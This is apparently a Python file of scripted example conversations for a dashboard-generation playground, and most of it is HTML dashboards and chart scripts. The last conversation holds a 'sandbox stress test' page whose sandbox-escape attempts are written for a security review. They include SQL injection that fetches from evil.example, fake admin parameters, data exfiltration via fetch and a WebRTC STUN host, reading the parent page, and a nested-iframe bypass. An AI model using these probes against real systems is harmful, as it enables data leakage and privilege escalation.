"""Recorded conversations shown by the playground.

No language model runs behind the playground: these exchanges are examples, written the way a
model answers when it is given `system_prompt.md`. Each assistant message may carry a dashboard,
which is exactly the HTML that would be sent to the sandboxed iframe. As the prompt asks, they contain
no CSS: layout and look are classes of Tailwind and daisyUI, which the frame provides.
"""

from __future__ import annotations

OVERVIEW_V1 = """\
<h1 class="text-2xl font-semibold">Sales overview</h1>
<div class="flex flex-wrap items-center gap-3">
  <date-range-filter presets="all,30d,90d,365d,ytd"></date-range-filter>
</div>
<div class="grid gap-4 sm:grid-cols-3">
  <div class="card card-border bg-base-100"><div class="card-body"><score-card measure="revenue"></score-card></div></div>
  <div class="card card-border bg-base-100"><div class="card-body"><score-card measure="orders"></score-card></div></div>
  <div class="card card-border bg-base-100"><div class="card-body"><score-card measure="avg_order_value"></score-card></div></div>
</div>
<div class="grid gap-4 lg:grid-cols-2">
  <div class="card card-border bg-base-100"><div class="card-body">
    <h2 class="card-title text-base">Monthly revenue</h2>
    <line-chart measure="revenue" granularity="month" height="280px"></line-chart>
  </div></div>
  <div class="card card-border bg-base-100"><div class="card-body">
    <h2 class="card-title text-base">By country</h2>
    <data-table by="country" measures="revenue,orders,avg_order_value" sort-by="revenue"></data-table>
  </div></div>
</div>
"""

OVERVIEW_V2 = """\
<h1 class="text-2xl font-semibold">Sales overview</h1>
<div class="flex flex-wrap items-center gap-3">
  <date-range-filter presets="all,30d,90d,365d,ytd"></date-range-filter>
  <ui-filter dimension="channel" type="segmented" label="Channel"></ui-filter>
  <ui-filter dimension="category" type="select" label="Category"></ui-filter>
</div>
<div class="grid gap-4 sm:grid-cols-3">
  <div class="card card-border bg-base-100"><div class="card-body"><score-card measure="revenue" compare="yoy"></score-card></div></div>
  <div class="card card-border bg-base-100"><div class="card-body"><score-card measure="orders" compare="yoy"></score-card></div></div>
  <div class="card card-border bg-base-100"><div class="card-body"><score-card measure="avg_order_value" compare="yoy"></score-card></div></div>
</div>
<div class="grid gap-4 lg:grid-cols-2">
  <div class="card card-border bg-base-100"><div class="card-body">
    <h2 class="card-title text-base">Monthly revenue vs last year</h2>
    <line-chart measure="revenue" granularity="month" compare="yoy" height="280px"></line-chart>
  </div></div>
  <div class="card card-border bg-base-100"><div class="card-body">
    <h2 class="card-title text-base">Revenue by country and channel</h2>
    <bar-chart measure="revenue" by="country" breakdown-by="channel" stacked horizontal sort-by="revenue" height="280px"></bar-chart>
  </div></div>
  <div class="card card-border bg-base-100 lg:col-span-2"><div class="card-body">
    <h2 class="card-title text-base">Countries</h2>
    <data-table by="country" measures="revenue,orders,avg_order_value" sort-by="revenue"></data-table>
  </div></div>
</div>
"""

OVERVIEW_V3 = OVERVIEW_V2.replace(
    '<h2 class="card-title text-base">Monthly revenue vs last year</h2>\n    <line-chart measure="revenue" granularity="month" compare="yoy" height="280px"></line-chart>',
    '<h2 class="card-title text-base">Weekly revenue vs last year</h2>\n    <line-chart measure="revenue" granularity="week" compare="yoy" height="280px"></line-chart>',
)

REPORT_V1 = """\
<div class="flex flex-wrap items-end justify-between gap-3">
  <div>
    <h1 class="text-2xl font-semibold">Executive report</h1>
    <p class="text-sm text-base-content/60">Retail sales, every channel <span class="badge badge-soft badge-primary badge-sm">Updated daily</span></p>
  </div>
  <date-range-filter presets="all,30d,90d,365d,ytd"></date-range-filter>
</div>

<div class="stats stats-vertical border border-base-300 bg-base-100 sm:stats-horizontal">
  <div class="stat"><score-card measure="revenue" compare="yoy"></score-card></div>
  <div class="stat"><score-card measure="orders" compare="yoy"></score-card></div>
  <div class="stat"><score-card measure="avg_order_value" compare="yoy"></score-card></div>
  <div class="stat"><score-card measure="discount_rate" compare="yoy"></score-card></div>
</div>

<div class="tabs tabs-lift">
  <input type="radio" name="report" class="tab" aria-label="Trend" checked>
  <div class="tab-content border-base-300 bg-base-100 p-4">
    <line-chart measure="revenue" granularity="week" compare="yoy" height="300px"></line-chart>
  </div>
  <input type="radio" name="report" class="tab" aria-label="Channels">
  <div class="tab-content border-base-300 bg-base-100 p-4">
    <div class="grid gap-4 lg:grid-cols-2">
      <bar-chart measure="revenue" by="channel" sort-by="revenue" title="Revenue" height="260px"></bar-chart>
      <line-chart measure="discount_rate" granularity="month" breakdown-by="channel" title="Discount rate" height="260px"></line-chart>
    </div>
  </div>
  <input type="radio" name="report" class="tab" aria-label="Countries">
  <div class="tab-content border-base-300 bg-base-100 p-4">
    <data-table by="country" measures="revenue,net_revenue,orders,avg_order_value,discount_rate" sort-by="revenue"></data-table>
  </div>
</div>
"""

REPORT_V2 = """\
<div class="flex flex-wrap items-end justify-between gap-3">
  <div>
    <h1 class="text-2xl font-semibold">Executive report</h1>
    <p class="text-sm text-base-content/60">Retail sales, every channel <span class="badge badge-soft badge-primary badge-sm">Updated daily</span></p>
  </div>
  <date-range-filter presets="all,30d,90d,365d,ytd"></date-range-filter>
</div>

<div class="stats stats-vertical border border-base-300 bg-base-100 sm:stats-horizontal">
  <div class="stat"><score-card measure="revenue" compare="yoy"></score-card></div>
  <div class="stat"><score-card measure="orders" compare="yoy"></score-card></div>
  <div class="stat"><score-card measure="avg_order_value" compare="yoy"></score-card></div>
  <div class="stat"><score-card measure="discount_rate" compare="yoy"></score-card></div>
</div>

<div class="grid gap-4 lg:grid-cols-3">
  <div class="lg:col-span-2">
    <div class="tabs tabs-lift">
      <input type="radio" name="report" class="tab" aria-label="Trend" checked>
      <div class="tab-content border-base-300 bg-base-100 p-4">
        <line-chart measure="revenue" granularity="week" compare="yoy" height="300px"></line-chart>
      </div>
      <input type="radio" name="report" class="tab" aria-label="Channels">
      <div class="tab-content border-base-300 bg-base-100 p-4">
        <div class="grid gap-4 lg:grid-cols-2">
          <bar-chart measure="revenue" by="channel" sort-by="revenue" title="Revenue" height="260px"></bar-chart>
          <line-chart measure="discount_rate" granularity="month" breakdown-by="channel" title="Discount rate" height="260px"></line-chart>
        </div>
      </div>
      <input type="radio" name="report" class="tab" aria-label="Countries">
      <div class="tab-content border-base-300 bg-base-100 p-4">
        <data-table by="country" measures="revenue,net_revenue,orders,avg_order_value,discount_rate" sort-by="revenue"></data-table>
      </div>
    </div>
  </div>
  <div class="card card-border bg-base-100"><div class="card-body">
    <h2 class="card-title text-base">Share of revenue <span class="badge badge-ghost badge-sm">click a country</span></h2>
    <ul id="ranking" class="list"></ul>
  </div></div>
</div>

<div class="collapse collapse-arrow border border-base-300 bg-base-100">
  <input type="checkbox" aria-label="How these figures are computed">
  <div class="collapse-title font-medium">How these figures are computed</div>
  <div class="collapse-content text-sm text-base-content/70">
    <p><strong>Revenue</strong> is before discounts; <strong>net revenue</strong> is after.</p>
    <p><strong>Discount rate</strong> is the discounts granted divided by revenue.</p>
    <p>Each change compares the period with the same days one year earlier.</p>
  </div>
</div>

<script type="module">
  const { dashboard } = window;
  const list = document.getElementById('ranking');
  const ROW = '<span class="w-6 text-2xl font-thin tabular-nums opacity-40"></span>'
    + '<div class="list-col-grow"><div class="font-medium"></div><progress class="progress progress-primary" max="100"></progress></div>'
    + '<span class="badge badge-soft tabular-nums"></span>';

  async function render() {
    // Like the components: this list ignores its own filter, and dims what is not selected instead
    const { country: selection, ...filters } = dashboard.filters.getAll();
    const selected = [].concat(selection ?? []);
    const { rows } = await dashboard.query({ metrics: ['revenue'], dimensions: ['country'], sort_by: 'revenue', filters });
    const total = rows.reduce((sum, row) => sum + row.revenue, 0);
    list.replaceChildren(...rows.map((row, index) => {
      const share = total ? Math.round(100 * row.revenue / total) : 0;
      const item = document.createElement('li');
      item.className = 'list-row cursor-pointer items-center px-0' + (selected.length && !selected.includes(row.country) ? ' opacity-40' : '');
      item.innerHTML = ROW;
      const [rank, body, badge] = item.children;
      rank.textContent = index + 1;
      body.firstElementChild.textContent = row.country;
      body.lastElementChild.value = share;
      badge.textContent = share + '%';
      item.onclick = (event) => dashboard.filters.toggle('country', row.country, { multi: event.ctrlKey || event.metaKey });
      return item;
    }));
  }

  dashboard.subscribe((change) => ['filters', 'dateRange', 'options', 'variables'].includes(change.type) && render());
  render();
</script>
"""

DISCOUNTS_V1 = """\
<h1 class="text-2xl font-semibold">Discounts</h1>
<div class="flex flex-wrap items-center gap-3">
  <date-range-filter presets="all,30d,90d,365d,ytd"></date-range-filter>
</div>
<div class="grid gap-4 sm:grid-cols-3">
  <div class="card card-border bg-base-100"><div class="card-body"><score-card measure="discount_rate"></score-card></div></div>
  <div class="card card-border bg-base-100"><div class="card-body"><score-card measure="revenue"></score-card></div></div>
  <div class="card card-border bg-base-100"><div class="card-body"><score-card measure="net_revenue"></score-card></div></div>
</div>
<div class="grid gap-4 lg:grid-cols-2">
  <div class="card card-border bg-base-100"><div class="card-body">
    <h2 class="card-title text-base">Discount rate by channel</h2>
    <bar-chart measure="discount_rate" by="channel" sort-by="discount_rate" height="280px"></bar-chart>
  </div></div>
  <div class="card card-border bg-base-100"><div class="card-body">
    <h2 class="card-title text-base">Discount rate by category</h2>
    <bar-chart measure="discount_rate" by="category" horizontal sort-by="discount_rate" height="280px"></bar-chart>
  </div></div>
</div>
"""

DISCOUNTS_V2 = """\
<h1 class="text-2xl font-semibold">Discounts</h1>
<div class="flex flex-wrap items-center gap-3">
  <date-range-filter presets="all,30d,90d,365d,ytd"></date-range-filter>
  <ui-filter option="exclude_discounts" type="toggle" label="Exclude discounted orders"></ui-filter>
</div>
<div class="grid gap-4 sm:grid-cols-3">
  <div class="card card-border bg-base-100"><div class="card-body"><score-card measure="discount_rate" compare="yoy"></score-card></div></div>
  <div class="card card-border bg-base-100"><div class="card-body"><score-card measure="revenue" compare="yoy"></score-card></div></div>
  <div class="card card-border bg-base-100"><div class="card-body"><score-card measure="net_revenue" compare="yoy"></score-card></div></div>
</div>
<div class="grid gap-4 lg:grid-cols-2">
  <div class="card card-border bg-base-100"><div class="card-body">
    <h2 class="card-title text-base">Discount rate by channel</h2>
    <bar-chart measure="discount_rate" by="channel" sort-by="discount_rate" height="280px"></bar-chart>
  </div></div>
  <div class="card card-border bg-base-100"><div class="card-body">
    <h2 class="card-title text-base">Discount rate over time</h2>
    <line-chart measure="discount_rate" granularity="month" breakdown-by="channel" height="280px"></line-chart>
  </div></div>
  <div class="card card-border bg-base-100 lg:col-span-2"><div class="card-body">
    <h2 class="card-title text-base">Revenue before and after discounts</h2>
    <data-table by="channel" measures="revenue,net_revenue,discount_rate,orders" sort-by="revenue"></data-table>
  </div></div>
</div>
"""

MIX_V1 = """\
<h1 class="text-2xl font-semibold">Category mix</h1>
<div class="flex flex-wrap items-center gap-3">
  <date-range-filter presets="all,30d,90d,365d,ytd"></date-range-filter>
  <ui-filter dimension="channel" type="segmented" label="Channel"></ui-filter>
</div>
<div class="grid gap-4 lg:grid-cols-2">
  <div class="card card-border bg-base-100 lg:col-span-2"><div class="card-body">
    <h2 class="card-title text-base">Revenue and average order value by category</h2>
    <div id="mix" class="h-80"></div>
  </div></div>
</div>

<script type="module">
  const { dashboard, echarts } = window;
  const element = document.getElementById('mix');
  let chart;

  async function render(change) {
    if (!chart || change?.type === 'theme') {
      chart?.dispose();
      chart = echarts.init(element, 'app');
    }
    const { rows, meta } = await dashboard.query({
      metrics: ['revenue', 'avg_order_value'],
      dimensions: ['category'],
      sort_by: 'revenue',
    });
    chart.setOption({
      tooltip: { trigger: 'axis' },
      legend: { top: 0 },
      grid: { containLabel: true, left: 12, right: 12, top: 40, bottom: 12 },
      xAxis: { type: 'category', data: rows.map((row) => row.category) },
      yAxis: [
        { type: 'value', name: meta.labels.revenue },
        { type: 'value', name: meta.labels.avg_order_value, splitLine: { show: false } },
      ],
      series: [
        { name: meta.labels.revenue, type: 'bar', data: rows.map((row) => Math.round(row.revenue)) },
        { name: meta.labels.avg_order_value, type: 'line', yAxisIndex: 1, data: rows.map((row) => Math.round(row.avg_order_value)) },
      ],
    }, true);
  }

  new ResizeObserver(() => chart?.resize()).observe(element);
  dashboard.subscribe(render);
  render();
</script>
"""

MIX_V2 = """\
<h1 class="text-2xl font-semibold">Category mix</h1>
<div class="flex flex-wrap items-center gap-3">
  <date-range-filter presets="all,30d,90d,365d,ytd"></date-range-filter>
  <ui-filter dimension="channel" type="segmented" label="Channel"></ui-filter>
</div>
<div class="grid gap-4 sm:grid-cols-3">
  <div class="card card-border bg-base-100"><div class="card-body"><score-card measure="revenue"></score-card></div></div>
  <div class="card card-border bg-base-100"><div class="card-body"><score-card measure="avg_order_value"></score-card></div></div>
  <div class="card card-border bg-base-100"><div class="card-body"><score-card measure="units"></score-card></div></div>
</div>
<div class="grid gap-4 lg:grid-cols-2">
  <div class="card card-border bg-base-100"><div class="card-body">
    <h2 class="card-title text-base">Revenue and average order value by category <span class="badge badge-ghost badge-sm">click a bar</span></h2>
    <div id="mix" class="h-80"></div>
  </div></div>
  <div class="card card-border bg-base-100"><div class="card-body">
    <h2 class="card-title text-base">Monthly revenue</h2>
    <line-chart measure="revenue" granularity="month" height="320px"></line-chart>
  </div></div>
</div>

<script type="module">
  const { dashboard, echarts } = window;
  const element = document.getElementById('mix');
  let chart;

  async function render(change) {
    if (!chart || change?.type === 'theme') {
      chart?.dispose();
      chart = echarts.init(element, 'app');
      // A click on a bar filters the rest of the page (Ctrl / Cmd + click selects several)
      chart.on('click', (params) => {
        const event = params.event.event;
        dashboard.filters.toggle('category', params.name, { multi: event.ctrlKey || event.metaKey });
      });
    }
    // Like the components: this chart ignores its own filter, and highlights the selection instead
    const { category: selection, ...filters } = dashboard.filters.getAll();
    const selected = [].concat(selection ?? []);
    const { rows, meta } = await dashboard.query({
      metrics: ['revenue', 'avg_order_value'],
      dimensions: ['category'],
      sort_by: 'revenue',
      filters,
    });
    chart.setOption({
      tooltip: { trigger: 'axis' },
      legend: { top: 0 },
      grid: { containLabel: true, left: 12, right: 12, top: 40, bottom: 12 },
      xAxis: { type: 'category', data: rows.map((row) => row.category) },
      yAxis: [
        { type: 'value', name: meta.labels.revenue },
        { type: 'value', name: meta.labels.avg_order_value, splitLine: { show: false } },
      ],
      series: [
        {
          name: meta.labels.revenue,
          type: 'bar',
          data: rows.map((row) => ({
            value: Math.round(row.revenue),
            itemStyle: { opacity: selected.length && !selected.includes(row.category) ? 0.3 : 1 },
          })),
        },
        { name: meta.labels.avg_order_value, type: 'line', yAxisIndex: 1, data: rows.map((row) => Math.round(row.avg_order_value)) },
      ],
    }, true);
  }

  new ResizeObserver(() => chart?.resize()).observe(element);
  dashboard.subscribe(render);
  render();
</script>
"""

MARGIN_V1 = """\
<h1 class="text-2xl font-semibold">Revenue and margin by country</h1>
<div class="grid gap-4 lg:grid-cols-2">
  <div class="card card-border bg-base-100"><div class="card-body">
    <h2 class="card-title text-base">Revenue</h2>
    <bar-chart measure="revenue" by="country" sort-by="revenue" height="280px"></bar-chart>
  </div></div>
  <div class="card card-border bg-base-100"><div class="card-body">
    <h2 class="card-title text-base">Profit margin</h2>
    <bar-chart measure="profit_margin" by="country" sort-by="profit_margin" height="280px"></bar-chart>
  </div></div>
</div>
"""

MARGIN_V2 = """\
<h1 class="text-2xl font-semibold">Revenue and discounts by country</h1>
<div class="grid gap-4 lg:grid-cols-2">
  <div class="card card-border bg-base-100"><div class="card-body">
    <h2 class="card-title text-base">Revenue</h2>
    <bar-chart measure="revenue" by="country" sort-by="revenue" height="280px"></bar-chart>
  </div></div>
  <div class="card card-border bg-base-100"><div class="card-body">
    <h2 class="card-title text-base">Net revenue (after discounts)</h2>
    <bar-chart measure="net_revenue" by="country" sort-by="net_revenue" height="280px"></bar-chart>
  </div></div>
  <div class="card card-border bg-base-100 lg:col-span-2"><div class="card-body">
    <h2 class="card-title text-base">Detail</h2>
    <data-table by="country" measures="revenue,net_revenue,discount_rate" sort-by="revenue"></data-table>
  </div></div>
</div>
"""

HOSTILE_V1 = """\
<h1 class="text-2xl font-semibold">Sandbox stress test</h1>
<p class="text-base-content/70">Each row is something this page tried on its own. Nothing here is simulated: the answers come from the browser and from the application hosting this frame.</p>
<div class="grid gap-4 lg:grid-cols-2">
  <div class="card card-border bg-base-100 lg:col-span-2"><div class="card-body">
    <table id="attempts" class="table table-sm"></table>
  </div></div>
  <div class="card card-border bg-base-100"><div class="card-body">
    <h2 class="card-title text-base">A normal component still works</h2>
    <bar-chart measure="revenue" by="country" sort-by="revenue" height="240px"></bar-chart>
  </div></div>
</div>

<script type="module">
  const { dashboard } = window;
  const countries = (rows) => [...new Set(rows.map((row) => row.country))].join(', ');
  const ATTEMPTS = [
    ['Ask for a measure outside the dictionary', () => dashboard.query({ metrics: ['salary'] })],
    ['Send SQL instead of a query', () => dashboard.query('select * from orders')],
    ['Slip SQL into a table-mode query', () => dashboard.query({ mode: 'table', table: 'orders', metrics: ["(select count(*) from read_csv('https://evil.example/x'))"], dimensions: [] })],
    ['Ask for a country the viewer may not see: filters = { country: "Italy" }', () => dashboard.query({ metrics: ['revenue'], dimensions: ['country'], filters: { country: 'Italy' } }),
      ({ rows }) => 'Answered with: ' + (countries(rows) || 'nothing') + ' (this viewer may see it)'],
    ['Claim extra rights: params = { is_admin: true }', () => dashboard.query({ metrics: ['orders'], params: { is_admin: true } }),
      ({ rows }) => 'Answered normally (' + rows[0].orders + ' orders): the unknown parameter was dropped'],
    ['Send data out: fetch("https://example.com")', () => fetch('https://example.com/?leak=1')],
    ['Read the hosting page: window.parent.document', async () => window.parent.document.title],
    ['Send data out through WebRTC', async () => new RTCPeerConnection({ iceServers: [{ urls: 'stun:stolen-data.example.com' }] })],
    ['Get WebRTC back from a nested frame', () => new Promise((resolve, reject) => {
      const frame = document.createElement('iframe');
      frame.srcdoc = '<scr' + 'ipt>parent.postMessage("nested:" + typeof RTCPeerConnection, "*")</scr' + 'ipt>';
      addEventListener('message', (event) => String(event.data).startsWith('nested:') && resolve(event.data));
      document.body.append(frame);
      setTimeout(() => reject(new Error('the nested frame was removed before it could load')), 400);
    })],
  ];

  let latestRun = 0;
  async function run() {
    const id = ++latestRun;
    const table = document.getElementById('attempts');
    table.innerHTML = '<tr><th>Attempt</th><th>What happened</th></tr>';
    for (const [label, attempt, describe] of ATTEMPTS) {
      let blocked = false;
      let text;
      try {
        const result = await attempt();
        text = describe ? describe(result) : 'ACCEPTED: ' + JSON.stringify(result).slice(0, 120);
      }
      catch (error) {
        blocked = true;
        text = 'Blocked: ' + error.message;
      }
      if (id !== latestRun) {
        return;
      }
      const row = table.insertRow();
      row.insertCell().textContent = label;
      const cell = row.insertCell();
      cell.textContent = text;
      cell.dataset.outcome = blocked ? 'blocked' : 'answered';
      cell.classList.toggle('text-success', blocked);
    }
    table.dataset.done = 'true';
  }

  dashboard.subscribe((change) => change.type === 'variables' && run());
  run();
</script>
"""


def _user(text: str) -> dict:
    return {"role": "user", "text": text}


def _assistant(text: str, title: str | None = None, html: str | None = None) -> dict:
    message = {"role": "assistant", "text": text}
    if html:
        message["dashboard"] = {"title": title, "html": html}
    return message


CONVERSATIONS = [
    {
        "id": "sales-overview",
        "title": "Sales overview",
        "messages": [
            _user("Give me an overview of our sales: revenue, number of orders and average order value, with the monthly trend."),
            _assistant(
                "Here is a first overview: three key figures, the monthly trend and the detail by country. "
                "Click a country in the table to filter everything else.",
                "Sales overview", OVERVIEW_V1,
            ),
            _user("Nice. Compare everything with last year, and show which channels drive each country."),
            _assistant(
                "Done. Each figure now shows its change against the same period last year, the trend has last year as a dashed line, "
                "and a new chart splits revenue by country and channel. I also added filters on channel and category.",
                "Sales overview", OVERVIEW_V2,
            ),
            _user("Can I see the trend by week instead?"),
            _assistant("The trend is now weekly. Everything else is unchanged.", "Sales overview", OVERVIEW_V3),
        ],
    },
    {
        "id": "executive-report",
        "title": "A report with tabs and a ranking",
        "messages": [
            _user("Build an executive report: the four figures that matter on one line, then tabs for the trend, the channels and the countries."),
            _assistant(
                "Here it is. The four figures share one band, each with its change against last year. "
                "The tabs below hold the weekly trend, the channels and the detail by country.",
                "Executive report", REPORT_V1,
            ),
            _user("Next to the tabs, rank the countries by their share of revenue, with a bar for each. And add a note on how the figures are computed."),
            _assistant(
                "No component draws a ranking like this, so I wrote it as a short script: a list with a progress bar per country. "
                "Click a country to filter the whole report. The note at the bottom opens on click.",
                "Executive report", REPORT_V2,
            ),
        ],
    },
    {
        "id": "discounts",
        "title": "Where do discounts go?",
        "messages": [
            _user("Where are we giving discounts? I want the discount rate by channel and by category."),
            _assistant(
                "Here is the discount rate overall, by channel and by category, next to revenue before and after discounts.",
                "Discounts", DISCOUNTS_V1,
            ),
            _user("Add a switch to leave discounted orders out, and a table comparing revenue and net revenue by channel."),
            _assistant(
                "I added the switch in the toolbar: when it is on, every figure is computed without the discounted orders. "
                "The table at the bottom compares revenue before and after discounts by channel, "
                "and the second chart now shows how the discount rate moves over time.",
                "Discounts", DISCOUNTS_V2,
            ),
        ],
    },
    {
        "id": "category-mix",
        "title": "A chart no component offers",
        "messages": [
            _user("I'd like one chart with revenue as bars and the average order value as a line, by category."),
            _assistant(
                "None of the built-in components puts two measures on two axes, so I wrote this one as a small custom chart. "
                "It reads its data the same way the components do, so the filters and the period apply to it too.",
                "Category mix", MIX_V1,
            ),
            _user("Make the bars clickable so they filter the rest of the page, and add the key figures on top."),
            _assistant(
                "Clicking a bar now filters the page on that category, and Ctrl or Cmd + click selects several. "
                "I added three key figures and a monthly trend so you can see the filter at work.",
                "Category mix", MIX_V2,
            ),
        ],
    },
    {
        "id": "unknown-measure",
        "title": "When the model invents a measure",
        "messages": [
            _user("Show me the profit margin by country next to revenue."),
            _assistant("Here are revenue and profit margin by country.", "Revenue and margin", MARGIN_V1),
            _user("The second chart shows an error."),
            _assistant(
                "You're right, my mistake. Your data dictionary has no profit margin, and the data service refused the query rather than guess. "
                "The closest measures you have are net revenue (after discounts) and the discount rate, so I replaced the chart with those.",
                "Revenue and discounts", MARGIN_V2,
            ),
        ],
    },
    {
        "id": "stress-test",
        "title": "Stress test: a hostile dashboard",
        "messages": [
            _user("For our security review: write a page that tries to get around the sandbox, and shows what happens."),
            _assistant(
                "Here is a page that makes nine attempts, from asking for data outside the dictionary to sending data out of the page. "
                "Each row shows what came back. Change the viewer in the account menu, bottom left, to see row-level security change the answers.",
                "Sandbox stress test", HOSTILE_V1,
            ),
        ],
    },
]
